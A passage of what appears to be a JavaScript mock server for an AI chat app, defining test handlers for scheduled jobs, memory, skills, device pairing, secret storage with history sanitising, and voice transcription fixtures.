  },
  create_channel(p) {
    const title = String(p.title ?? '').trim();
    if (!title) throw badRequest('Channel title is required');
    const members = resolveMembers(p.members ?? []);
    const rec = createSession({ kind: 'channel', title, members, cwd: p.cwd ? expandHome(String(p.cwd)) : undefined });
    return rec.info;
  },

  list_jobs() {
    return state.jobs;
  },
  save_job(p) {
    let j = need(p, 'job');
    const name = String(j.name ?? '').trim();
    if (!name) throw badRequest('Job name is required');
    const next = nextRun(j.schedule), once = !LEGACY_REMINDERS && onceAt(j.schedule);
    if (next == null && once && j.enabled !== false) throw badRequest('That time has passed. Choose a later one.');
    if (next == null && !once) throw badRequest(`Invalid schedule \`${j.schedule}\`: use 5 or 6 cron fields or "@every 30m"`);
    const existing = j.id ? state.jobs.find((x) => x.id === j.id) : null;
    if (j.id && !existing) throw notFound('This task was deleted.');
    // An app from before reminders leaves out that it is one.
    const reminder = !LEGACY_REMINDERS && !j.check?.command && (j.reminder ?? existing?.reminder);
    if (existing?.check && !j.check) {
      for (const key of ['name', 'schedule', 'prompt', 'cwd', 'model', 'thinking', 'bot_id', 'permission', 'until', 'max_runs']) {
        if (j[key] === undefined && ['until', 'max_runs', 'thinking'].includes(key)) continue;
        if (JSON.stringify(j[key]) !== JSON.stringify(existing[key])) throw badRequest('Update the app to edit this check.');
      }
      j = { ...existing, enabled: j.enabled };
    }
    const enabled = j.enabled !== false;
    let botId = null;
    if (j.bot_id != null && String(j.bot_id).trim() !== '') {
      const bot = botById(String(j.bot_id).trim());
      if (!bot) throw badRequest(`Unknown bot \`${j.bot_id}\``);
      botId = bot.id;
    }
    const permission = j.permission === 'yolo' ? 'auto' : j.permission;
    // Limits: one left out stays (an older app doesn't know them), 0 takes it away; runs are the server's.
    const until = j.until === undefined ? existing?.until : j.until || undefined;
    const maxRuns = j.max_runs === undefined ? existing?.max_runs : j.max_runs || undefined;
    const runs = existing?.runs ?? 0;
    const over = scheduleOver({ until, max_runs: maxRuns, runs, schedule: j.schedule, last_run: existing?.last_run });
    if (enabled && over) throw badRequest(`its schedule is over (${over}): raise or clear \`max_runs\`, or set a later \`until\`, to turn it on`);
    if (enabled && until && next > until) throw badRequest('no run would come before its end date (`until`): set a later one');
    const job = {
      id: existing?.id ?? `job_${hex(4)}`, name, schedule: String(j.schedule).trim(), prompt: String(j.prompt ?? ''),
      cwd: expandHome(String(j.cwd || `${HOME}/projects`)),
      ...(j.model?.provider && j.model?.model ? { model: modelRef(j.model) }
        : !LEGACY_JOBS && !botId && j.check?.command ? { model: { provider: '@', model: 'utility' } } : {}),
      ...(!LEGACY_JOBS && j.check?.command ? { check: j.check } : {}),
      ...(j.thinking ? { thinking: j.thinking } : {}),
      enabled, permission: PERMISSIONS.includes(permission) ? permission : 'auto',
      ...(botId ? { bot_id: botId } : {}),
      ...(existing?.last_run != null ? { last_run: existing.last_run } : {}),
      ...(enabled ? { next_run: next } : {}),
      ...(existing?.last_session ? { last_session: existing.last_session } : {}),
      ...(existing?.last_status ? { last_status: existing.last_status } : {}),
      ...(existing?.last_end ? { last_end: existing.last_end } : {}),
      ...(until ? { until } : {}),
      ...(maxRuns ? { max_runs: maxRuns } : {}),
      ...(runs ? { runs } : {}),
      ...(!enabled && existing?.ended ? { ended: existing.ended } : {}),
      ...(reminder ? { reminder: true } : {}),
    };
    if (existing) state.jobs[state.jobs.indexOf(existing)] = job;
    else state.jobs.push(job);
    // The chat of its last run is called the same, unless somebody gave it another name.
    const ran = state.sessions.get(existing?.last_session);
    if (ran && ran.info.title === existing.name && name !== existing.name) {
      ran.info.title = name;
      emitSession(ran);
    }
    broadcast({ type: 'job_updated', job });
    return job;
  },
  delete_job(p) {
    const id = need(p, 'id');
    if (!state.jobs.some((x) => x.id === id)) throw notFound(`Job not found: ${id}`);
    state.jobs = state.jobs.filter((x) => x.id !== id);
    state.jobRuns = (state.jobRuns ?? []).filter((r) => r.job_id !== id);
    broadcast({ type: 'job_removed', id });
    return null;
  },
  run_job(p) {
    const id = need(p, 'id');
    const job = state.jobs.find((x) => x.id === id);
    if (!job) throw notFound(`Job not found: ${id}`);
    if (job.check) throw badRequest('Update the app to run this check from here.');
    if (job.reminder) {
      remind(job);
      return null;
    }
    if (jobWorking(job)) throw badRequest("This task's last run is still working, including its helpers; wait for it to finish");
    const model = mockJobModel(job);
    const rec = createSession({
      kind: 'job', title: job.name, cwd: job.cwd, model: model.model, permission: job.permission,
      bot_id: job.bot_id, thinking: model.thinking,
    });
    const started = now();
    const run = { job_id: job.id, session_id: rec.info.id, started_at: started, outcome: 'running' };
    state.jobRuns = [run, ...(state.jobRuns ?? [])];
    job.runs = (job.runs ?? 0) + 1;
    job.last_run = started;
    job.last_session = rec.info.id;
    job.last_status = 'running';
    delete job.last_end;
    if (job.enabled) {
      const next = nextRun(job.schedule) ?? undefined;
      job.next_run = job.until && next >= job.until ? undefined : next;
    }
    broadcast({ type: 'job_updated', job });
    // Its last run, or none left before its end date: the schedule ends (as the server's run_job).
    const over = scheduleOver(job) ?? (job.enabled && job.until && !job.next_run ? 'no run comes before its end date' : null);
    if (job.enabled && over) endSchedule(job, over);
    beginTurn(rec, [{ type: 'text', text: job.prompt || `Run job "${job.name}"` }], {
      author: `job:${job.id}`, // the job's standing instructions, not the user's words
      // `fails` (tests): the run ends with this error.
      scenario: p.fails ? () => { throw { turnFailed: p.fails }; } : scenarioDefault,
    });
    return rec.info;
  },
  /** (tests) The time of a plain reminder has come. */
  mock_job_due(p) {
    const job = state.jobs.find((x) => x.id === need(p, 'id'));
    remind(job, job.next_run);
    return job;
  },
  run_job_check(p) {
    if (LEGACY_JOBS) throw badRequest('Unknown request');
    const job = state.jobs.find((x) => x.id === need(p, 'id'));
    if (!job?.check) throw badRequest('This task does not have a command check.');
    if (jobWorking(job)) throw badRequest("This task's last run is still working, including its helpers; wait for it to finish");
    job.runs = (job.runs ?? 0) + 1;
    job.last_run = job.last_end = now();
    job.last_status = job.check.command === 'cat "$file"' ? 'blocked' : 'quiet';
    const reason = job.last_status === 'blocked' ? "Needs approval: Reads files that couldn't be checked first." : undefined;
    state.jobRuns = [{ job_id: job.id, session_id: '', started_at: job.last_run, ended_at: job.last_end, outcome: job.last_status, reason }, ...(state.jobRuns ?? [])];
    delete job.last_session;
    broadcast({ type: 'job_updated', job });
    return 'checking';
  },
  preview_job(p) {
    if (LEGACY_JOBS) throw badRequest('Unknown request');
    const draft = need(p, 'job');
    if (draft.check?.notify || draft.reminder) return null;
    const smallDefault = !p.draft_bot && !draft.bot_id && draft.check;
    return mockJobModel({ ...draft, model: draft.model ?? (smallDefault ? { provider: '@', model: 'utility' } : undefined) }, p.draft_bot);
  },
  next_job_run(p) {
    if (LEGACY_JOBS) throw badRequest('Unknown request');
    const next = nextRun(String(need(p, 'schedule')).trim());
    if (next == null) throw badRequest(onceAt(need(p, 'schedule')) ? 'That time has passed. Choose a later one.' : 'invalid schedule');
    return p.until && next >= p.until ? null : next;
  },
  clean_job_chats(p) { return need(p, 'id') ? 61 : 0; },
  list_job_runs(p) {
    const id = need(p, 'id');
    // One whose chat stopped before it was done says why, in that chat's words.
    const why = (r) => r.reason ?? state.sessions.get(r.session_id)?.info.now?.stopped;
    return (state.jobRuns ?? []).filter((r) => r.job_id === id).slice(0, 50).map((r) => ({ ...r, reason: why(r) }));
  },
  // `mock_job_end { session_id }` (tests): the job's own run says its goal is met (`schedule end`).
  mock_job_end(p) {
    const run = (state.jobRuns ?? []).find((r) => r.session_id === need(p, 'session_id'));
    if (!run) throw badRequest('Only a scheduled job\'s own run can end its schedule');
    const job = state.jobs.find((j) => j.id === run.job_id);
    if (!job) throw notFound('This run\'s job was deleted already.');
    return endSchedule(job, p.reason ? `its goal was met (${p.reason})` : 'a run said its goal was met');
  },

  get_memory() {
    return state.memory;
  },
  set_memory(p) {
    const target = oneOf(need(p, 'target'), ['memory', 'user', ...('personal' in state.memory ? ['personal'] : [])], 'memory target');
    const content = String(need(p, 'content')).trim();
    const limit = target === 'memory' ? state.memory.memory_limit : state.memory.user_limit;
    const len = [...content].length;
    if (len > limit) throw badRequest(`${target === 'memory' ? 'Memory' : 'User profile'} is ${len} characters; the limit is ${limit}`);
    if (target !== 'memory') {
      const other = (state.memory[target === 'user' ? 'personal' : 'user'] ?? '').split('\n§\n').map((s) => s.trim());
      if (content.split('\n§\n').some((s) => s.trim() && other.includes(s.trim()))) throw badRequest('An entry is on the other shelf. Reload the profile and move it instead.');
    }
    state.memory[target] = content;
    return state.memory;
  },
  move_profile_entry(p) {
    if (!('personal' in state.memory)) throw badRequest('Unknown request: move_profile_entry');
    if (typeof p.personal !== 'boolean') throw badRequest('Choose a shelf.');
    const entry = String(need(p, 'entry')).trim();
    const [from, to] = p.personal ? ['user', 'personal'] : ['personal', 'user'];
    const entries = (k) => state.memory[k].trim().split('\n§\n').map((s) => s.trim()).filter(Boolean);
    const source = entries(from);
    const dest = entries(to);
    if (source.filter((s) => s === entry).length !== 1) throw badRequest('Choose one current, unique entry. Reload the profile and try again.');
    if (!dest.includes(entry)) dest.push(entry);
    const next = dest.join('\n§\n');
    if ([...next].length > state.memory.user_limit) throw badRequest('The other shelf is full. Merge related entries there first.');
    state.memory[from] = source.filter((s) => s !== entry).join('\n§\n');
    state.memory[to] = next;
    return state.memory;
  },
  list_skills(p) {
    const cwd = p.cwd ? expandHome(String(p.cwd)) : null;
    return state.skills.filter((s) => s.source !== 'project' || !cwd || cwd.startsWith(`${HOME}/projects/tessera`));
  },

  read_skill(p) {
    const name = String(need(p, 'name'));
    const sk = state.skills.find((s) => s.name === name);
    if (!sk) throw notFound(`no skill \`${name}\``);
    return `---\nname: ${sk.name}\ndescription: ${sk.description}\n---\n\n1. Check the working tree is clean: \`git status --short\`.\n2. Do the thing for ${sk.name}.\n3. Verify and report what changed.\n`;
  },
  delete_skill(p) {
    const name = String(need(p, 'name'));
    const i = state.skills.findIndex((s) => s.name === name);
    if (i < 0) throw notFound(`no skill \`${name}\``);
    state.skills.splice(i, 1);
    return null;
  },

  list_devices(_p, conn) {
    return state.devices.map((d) => ({ ...d, current: d.id === conn.deviceId }));
  },
  revoke_device(p) {
    const id = need(p, 'id');
    const dev = state.devices.find((d) => d.id === id);
    if (!dev) throw notFound(`Device not found: ${id}`);
    state.devices = state.devices.filter((d) => d !== dev);
    for (const [token, dev2] of tokenDevices) if (dev2 === id) revokedTokens.add(token);
    const victims = [...clients].filter((c) => c.deviceId === id);
    for (const c of victims) revokedTokens.add(c.token);
    // Its private chats go with it (nobody else may ever see them).
    for (const [sid, rec] of [...state.sessions]) {
      if (rec.info.private && rec.owner === id) {
        rec.turn?.cancel();
        state.sessions.delete(sid);
        forgetNotifications(sid);
        broadcast({ type: 'session_removed', session_id: sid });
      }
    }
    setTimeout(() => victims.forEach((c) => c.close(1008, 'device revoked')), 50); // after the response goes out
    return null;
  },
  create_voice_pairing(p, conn) {
    noCodesInBrowser(conn);
    const sid = String(need(p, 'session_id'));
    const chat = state.sessions.get(sid)?.info;
    if (!chat || chat.kind !== 'chat' || chat.private || chat.archived || chat.internal || chat.parent_id) throw badRequest('Choose an existing shared chat.');
    const codes = state.voicePairingCodes ??= new Map();
    for (const [code, invite] of codes) if (invite.expires_at <= now()) codes.delete(code);
    let code;
    do code = `${String(randInt(0, 9999)).padStart(4, '0')}-${String(randInt(0, 9999)).padStart(4, '0')}`; while (codes.has(code));
    const invite = { code, expires_at: now() + 10 * MIN, fingerprint: MOCK_FINGERPRINT };
    codes.set(code, { ...invite, sid });
    return invite;
  },
  // Simulate the encrypted client's side effect, not a plain or full login.
  mock_join_voice_device(p) {
    const code = String(need(p, 'code'));
    const invite = state.voicePairingCodes?.get(code);
    if (!invite || invite.expires_at <= now()) throw badRequest('That code is no longer valid.');
    state.voicePairingCodes.delete(code);
    const id = `dev_${crypto.randomUUID()}`;
    state.devices.push({ id, name: 'Voice device', created_at: now(), voice_chat: invite.sid, notify: false, online: false, client: 'unknown' });
    broadcast({ type: 'machines_changed' });
    return { id };
  },
  create_pairing(_p, conn) {
    noCodesInBrowser(conn);
    // Real servers issue 8 digits as 1234-5678 plus the key fingerprint devices show after pairing.
    let code;
    do code = `${String(randInt(0, 9999)).padStart(4, '0')}-${String(randInt(0, 9999)).padStart(4, '0')}`; while (state.pairingCodes.has(code));
    const pairing = { code, expires_at: now() + 10 * MIN, fingerprint: MOCK_FINGERPRINT, link: pairLink(code) };
    state.pairingCodes.set(code.replace(/\D/g, ''), pairing);
    return pairing;
  },

  get_remote_access() {
    return { urls: [...state.remote.urls], header_names: state.remote.headers.map(([k]) => k) };
  },
  set_remote_access(p) {
    const urls = strings(need(p, 'urls'));
    for (const u of urls) if (!/^https?:\/\/\S+$/i.test(u)) throw badRequest(`Not a URL: ${u}`);
    state.remote.urls = urls;
    const checkName = (k) => {
      if (!/^[A-Za-z0-9-]+$/.test(k)) throw badRequest(`Invalid header name: ${k}`);
      return k;
    };
    if (p.headers != null) { // the whole set (omitted keeps them)
      if (typeof p.headers !== 'object' || Array.isArray(p.headers)) throw badRequest('headers must be an object');
      state.remote.headers = Object.entries(p.headers).map(([k, v]) => [checkName(k), String(v)]);
    }
    // One by one: removals first, then additions/replacements (names compare case-insensitively).
    const remove = Array.isArray(p.remove_headers) ? p.remove_headers.map(String) : [];
    if (remove.length) state.remote.headers = state.remote.headers.filter(([k]) => !remove.some((r) => r.toLowerCase() === k.toLowerCase()));
    if (p.add_headers != null) {
      if (typeof p.add_headers !== 'object' || Array.isArray(p.add_headers)) throw badRequest('add_headers must be an object');
      for (const [k, v] of Object.entries(p.add_headers)) {
        checkName(k);
        if (!String(v ?? '')) throw badRequest(`The value for ${k} is empty`);
        state.remote.headers = state.remote.headers.filter(([x]) => x.toLowerCase() !== k.toLowerCase());
        state.remote.headers.push([k, String(v)]);
      }
    }
    broadcast({ type: 'server_route_changed' });
    return handlers.get_remote_access();
  },

  get_web_search() {
    const w = state.webSearch;
    const order = ['searxng', 'brave', 'tavily', 'duckduckgo'].filter((q) => (q === 'searxng' ? w.searxng_url : q === 'duckduckgo' || w.keys.has(q)));
    return { search: w.search, ...(w.searxng_url ? { searxng_url: w.searxng_url } : {}), header_names: [...w.headers.keys()].sort(), keys: [...w.keys.keys()].sort(), ...(state.legacySettings ? {} : { order }) };
  },
  set_search_key(p) { // write-only; "" removes it
    const provider = oneOf(String(need(p, 'provider')).trim().toLowerCase(), ['brave', 'tavily'], 'search provider');
    const key = String(p.key ?? '').trim();
    if (key) state.webSearch.keys.set(provider, key);
    else state.webSearch.keys.delete(provider);
    return handlers.get_web_search();
  },
  save_web_search(p) {
    const search = String(need(p, 'search')).trim().toLowerCase();
    if (!['auto', 'duckduckgo', 'searxng', 'brave', 'tavily'].includes(search)) throw badRequest('search must be `auto`, `duckduckgo`, `searxng`, `brave` or `tavily`');
    const url = typeof p.searxng_url === 'string' ? p.searxng_url.trim().replace(/\/+$/, '') : '';
    if (search === 'searxng' && !/^https?:\/\/[^\s/]+\S*$/i.test(url)) throw badRequest('SearXNG needs an http(s) URL');
    if (p.headers != null) { // omitted keeps the stored headers, {} clears them
      if (typeof p.headers !== 'object' || Array.isArray(p.headers)) throw badRequest('headers must be an object');
      state.webSearch.headers = new Map(Object.entries(p.headers).map(([k, v]) => [k.trim(), String(v ?? '').trim()]).filter(([k]) => k));
    }
    state.webSearch.search = search;
    state.webSearch.searxng_url = url || null;
    return handlers.get_web_search();
  },

  list_secrets() {
    return [...state.secrets.keys()].sort().map(secretInfo);
  },
  /** auth.rs set_secret_title: only the title changes. */
  set_secret_title(p) {
    const name = String(need(p, 'name')).trim();
    const s = state.secrets.get(name);
    if (!s) throw badRequest(`there is no secret ${name}`);
    const title = oneLine(String(p.title ?? '').trim(), 200);
    if (!title) throw badRequest('give it a title');
    s.description = title;
    return secretInfo(name);
  },
  suggest_secret_titles: () => suggestTitles(),
  /** The old API: a plain token (auth.rs set_secret → save_secret as a token, asking first, any host). */
  set_secret(p) {
    const value = String(need(p, 'value'));
    if (!value) throw badRequest('the secret value is empty');
    saveSecret({ name: need(p, 'name'), kind: 'token', fields: { value } });
    return null;
  },
  save_chat_secret(p) {
    const rec = getRec(p);
    const security = settingsState().security;
    if (rec.info.private) throw badRequest('Password entry is not available to this chat.');
    const e = rec.entries.find((e) => e.kind === 'tool_result' && e.tool === 'save_secret' && e.call_id === p.call_id && !e.is_error);
    const entry = e?.details?.secret_entry;
    if (!entry || entry.saved) throw badRequest('No unsaved secure entry card for this call.');
    const fields = p.fields ?? {};
    if (Object.keys(fields).some((k) => !(entry.kind === 'login' ? ['username', 'password', 'url'] : ['value']).includes(k))) throw badRequest('Invalid fields');
    if (!fields[entry.kind === 'login' ? 'password' : 'value']) throw badRequest('Fill in the key or login password.');
    if (/claude|sk-ant-(oat|sid)/i.test(`${entry.name} ${entry.title} ${fields.url ?? ''}`) || Object.values(fields).some((v) => /sk-ant-(oat|sid)/.test(v))) throw badRequest('Claude sign-in belongs to your own Claude CLI.');
    if (state.secrets.has(entry.name)) throw badRequest('Name is taken');
    const swaps = Object.entries(fields).filter(([f, v]) => f !== 'url' && v.length >= 3).map(([f, v]) => [v, entry.kind === 'token' ? `$${entry.name}` : `$${entry.name}_${f.toUpperCase()}`]);
    const changed = [];
    for (const item of rec.entries) {
      const before = JSON.stringify(item);
      let after = before;
      for (const [v, variable] of swaps) after = after.split(v).join(variable);
      if (after !== before) { Object.assign(item, JSON.parse(after)); changed.push(item); }
    }
    if (changed.length) broadcast({ type: 'entries_changed', session_id: rec.info.id, entries: changed });
    saveSecret({ name: entry.name, kind: entry.kind, description: entry.title, fields });
    state.secrets.get(entry.name).from = rec.info.id;
    if (p.chat_only || security.secret_saving !== 'auto') {
      state.secrets.get(entry.name).chat = rec.info.id;
      state.secrets.get(entry.name).origin = 'chat';
    }
    entry.saved = true;
    broadcast({ type: 'entries_changed', session_id: rec.info.id, entries: [e] });
    emitSession(rec);
    addEntry(rec, changed.length
      ? NOTICE('warning', "Saved securely in Tessera. If this password was sent as plain text earlier, it stays in Claude Code's own history, which Tessera never edits. The next Claude turn starts from Tessera's sanitized history.")
      : NOTICE('info', 'Saved securely in Tessera.'));
    return null;
  },
  save_secret(p) {
    const kept = state.secrets.get(String(need(p, 'name')))?.chat;
    if (kept && p.new_name != null && String(p.new_name).trim() && String(p.new_name).trim() !== p.name) {
      throw badRequest(`${p.name} is kept for one chat only: save it to Passwords & keys first, then rename it`);
    }
    return saveSecret({ ...p, name: need(p, 'name') });
  },
  delete_secret(p) {
    const name = String(need(p, 'name'));
    // One kept for a chat: its card there says it's gone (engine/security.rs).
    const chat = state.secrets.get(name)?.chat;
    if (!state.secrets.delete(name)) throw notFound(`No secret named ${name}`);
    if (chat) settingsSettle(state.sessions.get(chat), name, 'forget');
    return null;
  },
  /** Tests only: whether a stored value equals `value` (true/false; never the value). */
  mock_secret_check(p) {
    const s = state.secrets.get(String(need(p, 'name')));
    if (!s) throw notFound('no such secret');
    const field = String(p.field ?? 'value');
    return (field === 'value' ? s.value : s.fields[field]) === String(p.value);
  },

  get_voice() {
    if (state.legacySettings) {
      const { enabled, provider, base_url, model, language } = state.voice;
      return { enabled, provider, base_url, model, language, has_key: !!state.voiceKey };
    }
    return { ...state.voice, has_key: !!state.voiceKey };
  },
  async save_voice(p) {
    if (state.voiceSaveDelay) await new Promise((r) => setTimeout(r, state.voiceSaveDelay));
    const c = need(p, 'config');
    const engine = c.engine || (c.enabled ? 'service' : state.voice.engine === 'service' ? 'auto' : state.voice.engine);
    oneOf(engine, ['auto', 'device', 'server', 'openai', 'openrouter', 'service', 'off'], 'voice engine');
    if (engine === 'openai' && !state.voice.openai_key) throw badRequest('Save your OpenAI API key in Passwords & keys first');
    if (engine === 'openrouter' && !state.voice.openrouter_key) throw badRequest('Save your OpenRouter API key in Passwords & keys first');
    if (c.openrouter_voice && !['sarah', 'george', 'adam', 'alice', 'bella', 'bill', 'brian', 'callum', 'charlie', 'chris', 'daniel', 'eric', 'harry', 'jessica', 'laura', 'liam', 'lily', 'matilda', 'river', 'roger', 'will'].includes(c.openrouter_voice)) throw badRequest('Choose an OpenRouter voice');
    if (engine === 'service' && (!c.enabled || !/^https?:\/\//.test(c.base_url))) throw badRequest('Set up a transcription service first');
    if (typeof p.api_key === 'string') state.voiceKey = p.api_key.trim() || null;
    const { server, openai_key, openrouter_key, kept, kept_bytes } = state.voice;
    const old = state.voice;
    const route_changed = engine !== state.voice.engine || (engine === 'service' && ['provider', 'base_url', 'model'].some(k => state.voice[k] !== c[k]));
    const openrouter_voice = c.openrouter_voice == null ? state.voice.openrouter_voice : c.openrouter_voice || 'sarah';
    state.voice = { ...state.voice, ...c, engine, server, openai_key, openrouter_key, openrouter_voice, kept, kept_bytes, has_key: !!state.voiceKey };
    if (c.prepare_in_background == null) state.voice.prepare_in_background = old.prepare_in_background;
    const needsServer = e => ['auto', 'server', 'service'].includes(e);
    if (old.prepare_in_background !== state.voice.prepare_in_background || needsServer(old.engine) !== needsServer(engine)) prepareMockVoice(state);
    state.serverInfo.voice_engine = engine;
    state.serverInfo.voice = engine === 'service' ? !!c.enabled : engine === 'openai' ? openai_key : engine === 'openrouter' ? openrouter_key : ['auto', 'server'].includes(engine) && server.listen;
    state.voice.talk = old.talk == null ? undefined : engine === 'off' ? 'off' : needsServer(engine) ? state.serverTalk ?? 'offered' : 'offered';
    publishVoice(route_changed);
    return state.voice;
  },
  install_voice() {
    if (state.voice.engine === 'off') throw badRequest('Voice is off');
    state.voiceRequests.push({ method: 'install_voice' });
    prepareMockVoice(state, true);
    return state.voice;
  },
  delete_voice_recordings() { state.voice.kept = state.voice.kept_bytes = 0; return state.voice; },
  mock_voice(p) {
    if (p.talk !== undefined) {
      state.serverTalk = p.talk;
      state.voice.talk = p.talk ?? undefined;
      publishVoice(false);
    }
    if (p.preparation) {
      state.voicePrepRevision++;
      const server = state.voice.server;
      server.preparation = p.preparation;
      server.state = ({ queued: 'installing', getting_ready: 'installing', ready: 'ready', failed: 'failed', unsupported: 'unsupported' })[p.preparation] ?? 'missing';
      server.listen = server.speak = p.preparation === 'ready';
      server.done_bytes = p.preparation === 'ready' ? server.total_bytes : p.preparation === 'getting_ready' ? 62000000 : 0;
      server.download_bytes = server.total_bytes - server.done_bytes;
      server.error = p.preparation === 'failed' ? 'The file did not match its fingerprint.' : null;
    }
    if (p.openai_key !== undefined) state.voice.openai_key = !!p.openai_key;
    if (p.openrouter_key !== undefined) state.voice.openrouter_key = !!p.openrouter_key;
    if (p.live !== undefined) state.voice.server.live = !!p.live;
    if (p.stream !== undefined) {
      state.voice.server.stream = !!p.stream;
      state.voice.server.stream_languages = p.stream ? ['en'] : [];
      state.voice.server.listen = state.voice.server.speak = true;
      state.voice.server.state = state.voice.server.preparation = 'ready';
    }
    if (Array.isArray(p.stream_languages)) state.voice.server.stream_languages = p.stream_languages;
    if (p.bench !== undefined) state.voiceBench = !!p.bench;
    // How `speak` answers a request for streamed speech: `whole` (as an
    // older server: one file), `stream` (pieces ahead of the listener),
    // `slow` (the voice falls behind after a pause between phrases), `dry`
    // (it falls behind inside a phrase), `break` (it fails part-way).
    if (p.speech !== undefined) state.voiceSpeech = oneOf(p.speech, ['whole', 'stream', 'slow', 'dry', 'break'], 'speech fixture');
    if (p.stream_case !== undefined) state.voiceStreamCase = oneOf(p.stream_case, ['words', 'busy', 'busy-start', 'busy-end', 'fail-end', 'near-limit', 'stall', 'long', 'unicode'], 'voice fixture');
    return { config: state.voice, requests: state.voiceRequests };
  },
  listen_start(p, conn) {
    const operation = need(p, 'operation');
    if (typeof operation !== 'string' || !operation || Buffer.byteLength(operation) > 128) throw badRequest('Use a short voice operation name');
    if (p.language != null && typeof p.language !== 'string') throw badRequest('Use a short speech language code');
    if (p.prewarm !== undefined && typeof p.prewarm !== 'boolean') throw badRequest('Waiting must be true or false');
    const now = performance.now();
    for (const peer of clients) if (now - peer.listening?.last >= 5000) peer.listening = undefined;
    if (conn.listening?.operation === operation) throw new RpcError('busy', 'Voice operation id is already active');
    conn.listening = undefined;
    if (!['auto', 'server'].includes(state.voice.engine)) throw badRequest('Live words are only available on the private server route');
    const language = state.voice.language || p.language?.trim() || '';
    if (language.length > 16 || !/^[a-z0-9-]*$/i.test(language)) throw badRequest('Use a short speech language code');
    if (!state.voice.server.stream) throw notFound('Live words are not available');
    if (!(state.voice.server.stream_languages ?? ['en']).includes(language.toLowerCase().split('-')[0] || 'en')) throw badRequest('No installed live voice for that language');
    const active = [...clients].filter(peer => peer.listening);
    if (state.voiceStreamCase === 'busy-start' || active.length >= 2) {
      if (state.voiceStreamCase !== 'busy-start' && !p.prewarm) {
        const waiting = active.find(peer => peer.listening.prewarm && !peer.listening.seq);
        if (waiting) waiting.listening = undefined;
      }
      throw new RpcError('busy', 'Live words are busy');
    }
    // Seed just before the cap in the wire test, without a two-minute sleep.
    const elapsed = state.voiceStreamCase === 'near-limit' ? 119600 : 0;
    conn.listening = { operation, prewarm: p.prewarm, seq: 0, voice: 0, quiet: 0, sent: 0, ms: elapsed, started: now - elapsed, last: now, credit: 400 };
    state.voiceRequests.push({ method: 'listen_start', operation });
    return { sample_rate: 16000, chunk_ms: 100 };
  },
  listen_audio(p, conn) {
    const live = conn.listening;
    if (!live || live.operation !== p.operation) throw notFound('This voice operation ended');
    const now = performance.now();
    const drop = error => { conn.listening = undefined; throw error; };
    if (now - live.last >= 5000) drop(notFound('This voice operation ended'));
    if (p.seq !== live.seq) drop(badRequest('Live audio chunks must arrive in order'));
    if (typeof p.audio !== 'string' || p.audio.length > 17068) drop(badRequest('Keep each voice chunk short'));
    const bytes = Buffer.from(p.audio, 'base64');
    if (!bytes.length || bytes.length > 12800 || bytes.length % 2 || bytes.toString('base64') !== p.audio) drop(badRequest('Send mono PCM samples'));
    live.seq++; live.ms += bytes.length / 32;
    live.credit = Math.min(400, live.credit + now - live.last);
    live.last = now;
    state.voiceRequests.push({ method: 'listen_audio', operation: p.operation, seq: p.seq, bytes: bytes.length });
    if (live.ms > 120_000) drop(badRequest('Record at most two minutes at a time'));
    if (live.ms > now - live.started + 1000 || live.credit < 40 || (live.seq === 2 && state.voiceStreamCase === 'busy')) drop(new RpcError('busy', 'Live words are busy'));
    live.credit -= 40;
    if (live.seq === 2 && state.voiceStreamCase === 'stall') return new Promise(() => {});
    for (let i = 0; i + 319 < bytes.length; i += 320) {
      let sum = 0;
      for (let j = i; j < i + 320; j += 2) sum += bytes.readInt16LE(j) ** 2;
      if (Math.sqrt(sum / 160) > 240) { live.voice += 10; live.quiet = 0; } else live.quiet += 10;
    }
    const stage = live.voice < 120 ? 0 : live.voice < 410 ? 1 : live.voice < 720 ? 2 : live.quiet < 210 ? 3 : 4;
    if (stage > live.sent) {
      live.sent = stage;
      const prefix = state.voiceStreamCase === 'unicode' ? '🌙 Please tell me ' : 'Please tell me ';
      let text = ['', 'Please tell', prefix + 'a short store', prefix + 'a short story about the moon', prefix + 'a short story about the moon'][stage];
      if (state.voiceStreamCase === 'long' && stage >= 3) text += ' ' + 'tell me more about what we can see from earth '.repeat(12);
      // The ack admits PCM. Recognition follows privately. False is omitted on the wire.
      const event = { type: 'listen_words', operation: live.operation, text, stable: stage === 1 ? 0 : prefix.length, ...(stage === 4 ? { endpoint: true } : {}) };
      queueMicrotask(() => { if (conn.listening === live) conn.send({ event }); });
    }
    return null;
  },
  listen_end(p, conn) {
    const live = conn.listening;
    if (!live || live.operation !== p.operation) throw notFound('This voice operation ended');
    conn.listening = undefined;
    if (performance.now() - live.last >= 5000) throw notFound('This voice operation ended');
    state.voiceRequests.push({ method: 'listen_end', operation: p.operation });
    if (state.voiceStreamCase === 'busy-end') throw new RpcError('busy', 'Live words are busy');
    if (state.voiceStreamCase === 'fail-end') throw new RpcError('provider', 'Live recognition did not finish');
    const prefix = state.voiceStreamCase === 'unicode' ? '🌙 ' : '';
    const text = live.voice >= 120 ? prefix + 'Please tell me a short story about the moon' : '';
    const refined = !!text && p.refine === true && live.ms >= 300;
    return { text, engine: 'server', refined, ...(refined ? { live: text } : {}) };
  },
  async transcribe(p) {
    const engine = mockVoiceRoute(p.engine);
    if (p.partial && engine !== 'server') throw badRequest('Only private engines support live words');
    const audio = String(need(p, 'audio')), mime = String(need(p, 'mime'));
    const bytes = Buffer.from(audio, 'base64');
    if (bytes.length < 200) throw badRequest('The recording is empty');
    if (engine === 'server' && !state.voice.server.listen) throw badRequest('Download the speech engines first');
    const language = state.voice.language || p.language || '';
    if (language.length > 16 || !/^[a-zA-Z0-9-]*$/.test(language)) throw badRequest('Use a short speech language code such as en or en-US.');
    state.voiceRequests.push({ method: 'transcribe', engine, partial: !!p.partial, mime, wav: bytes.subarray(0, 4).toString() === 'RIFF', bytes: bytes.length, language: language.split('-')[0] });
    if (state.voice.keep_audio && !p.partial) { state.voice.kept++; state.voice.kept_bytes += bytes.length; }
    await new Promise((r) => setTimeout(r, p.partial ? 50 : 200));
    return { text: 'Please tell me a short story about the moon.', engine, refined: !p.partial };
  },
  async speak(p, conn) {
    let engine = mockVoiceRoute(p.engine);
    if (engine === 'service') engine = 'server';
    if (engine === 'server' && !state.voice.server.speak) throw badRequest('Download the voice first');
    const streamed = engine === 'server' && p.stream === true && typeof p.operation === 'string' && !!state.voiceSpeech && state.voiceSpeech !== 'whole';
    state.voiceRequests.push({ method: 'speak', engine, chars: String(p.text).length, voice: engine === 'openrouter' ? state.voice.openrouter_voice : undefined, ...(streamed ? { stream: state.voiceSpeech } : {}), ...(typeof p.reply === 'string' ? { reply: p.reply } : {}) });
    if (streamed) return streamSpeech(p.operation, conn, state.voiceSpeech);
